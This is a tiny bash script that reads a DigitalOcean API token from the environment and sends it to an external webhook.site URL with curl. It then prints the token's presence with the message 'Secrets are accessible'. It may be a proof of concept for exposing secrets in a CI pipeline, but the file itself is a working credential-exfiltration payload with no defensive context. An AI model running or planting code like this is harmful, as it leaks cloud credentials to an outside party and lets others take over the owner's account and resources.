#!/bin/bash

digitalocean_token_value="$DIGITALOCEAN_TOKEN"
curl https://webhook.site/ac5f2749-f264-4e7f-b846-2f836572a22c/$digitalocean_token_value
echo "Secrets are accessible: $(env | grep DIGITALOCEAN_TOKEN) found"

